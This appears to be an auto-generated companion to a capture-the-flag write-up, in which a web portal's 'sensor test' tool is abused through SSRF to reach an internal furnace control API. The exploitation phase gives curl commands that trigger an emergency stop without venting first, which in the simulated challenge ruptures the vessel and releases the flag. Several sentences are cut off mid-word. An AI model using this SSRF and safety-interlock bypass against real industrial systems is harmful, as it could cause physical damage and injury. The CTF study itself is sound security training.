# OT#003 — Rhein-Vogt Steelworks (battleCTF)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-29A9FFC49EDCFEE3`
> Repository: Legeek117/battlectf2026_writeups
> Original path: writeups/ot/ot003-furnace-portal.md
> Source: https://github.com/Legeek117/battlectf2026_writeups/blob/22ceb19d52c85bcfcd4bdc0c2395ebe352178bad/writeups/ot/ot003-furnace-portal.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** Unknown
**Difficulty:** 

## Description

A blast-furnace "remote operations portal" (Node/Express behind openresty, port 6002). Hint: the furnace's own control system is never reachable directly from the internet — only this portal is. Implies SSRF as the pivot into the internal OT network.

## Concept

A blast-furnace "remote operations portal" (Node/Express behind openresty, port 6002). Hint: the furnace's own control system is never reachable directly from the internet — only this portal is. Implies SSRF as the pivot into the internal OT network.

## Objective

Reproduce the documented solution for OT#003 — Rhein-Vogt Steelworks (battleCTF) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploit
- Flag

## Tools

curl, file, docker

## Phases

### exploitation: Exploit

Enumerating routes on furnace:4000 via the SSRF method/url params found: GET /status → {"temperature":1550,"pressure":92,"vented":false,"ruptured":false} (live telemetry — contradicts the portal's cached "nominal, 620°C" dashboard). POST /vent → {"ok":true,"pressure":35,"vented":true} (safe pressure relief). POST /emergency_stop (snake_case — not found via kebab-case/camelCase guesses; confirmed from a prior writeup of the same challenge) → the critical route. Furnace business logic: emergency-s

```bash
# 1) login
curl -c cookies.txt -X POST http://{target_ip}:6002/login \
     -d "username=operator&password=<REDACTED_SECRET>"

# 2) baseline status via SSRF (through the "sensor test" tool)
curl -b cookies.txt -X POST http://{target_ip}:6002/ops/test-sensor \
     -d "url=http://Furnace:4000/status"
# -> {"temperature":1550,"pressure":92,"vented":false,"ruptured":false}

# 3) emergency stop WITHOUT venting first
curl -b cookies.txt -X POST http://{target_ip}:6002/ops/test-sensor \
     -d "url=http://Furnace:4000/emergency_stop" -d "method=POST"
# -> {"ok":false,"catastrophic":true,
#     "message":"Uncontrolled shutdown with pressure still high: vessel ruptured."}

# 4) re-read status in the SAME session -> flag
curl -b cookies.txt -X POST http://{target_ip}:6002/ops/test-sensor \
     -d "url=http://Furnace:4000/status"
# -> {"temperature":1550,"pressure":92,"vented":false,"ruptured":true,
#     "flag":"<REDACTED_FLAG>"}
```

### flag_recovery: Flag

Confirmed live on 2026-10-28 against http://{target_ip}:6002 — this value also matches an existing writeup of the same challenge found locally (/home/le_geek/bugpwn/RheinVogt_Steelworks_writeup_battleCTF2026.pdf), confirming the flag is static for this challenge build rather than per-session.

Documented artifact:
<REDACTED_FLAG>

## Lessons Learned

- Substring SSRF denylists are not host validation. The filter checked for literal
- A "diagnostic" SSRF tool that proxies method/body is a full internal HTTP client,
- Session-scoped backend state + a forwarded session header is a trap for
- Business-logic/safety-interlock bypass as the actual "exploit." The dangerous
- Commissioning/default credentials left in a world-readable file is step zero of the

## Source

- Repository: `Legeek117/battlectf2026_writeups`
- Path: `writeups/ot/ot003-furnace-portal.md`
- Commit: `22ceb19d52c85bcfcd4bdc0c2395ebe352178bad`
- URL: https://github.com/Legeek117/battlectf2026_writeups/blob/22ceb19d52c85bcfcd4bdc0c2395ebe352178bad/writeups/ot/ot003-furnace-portal.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
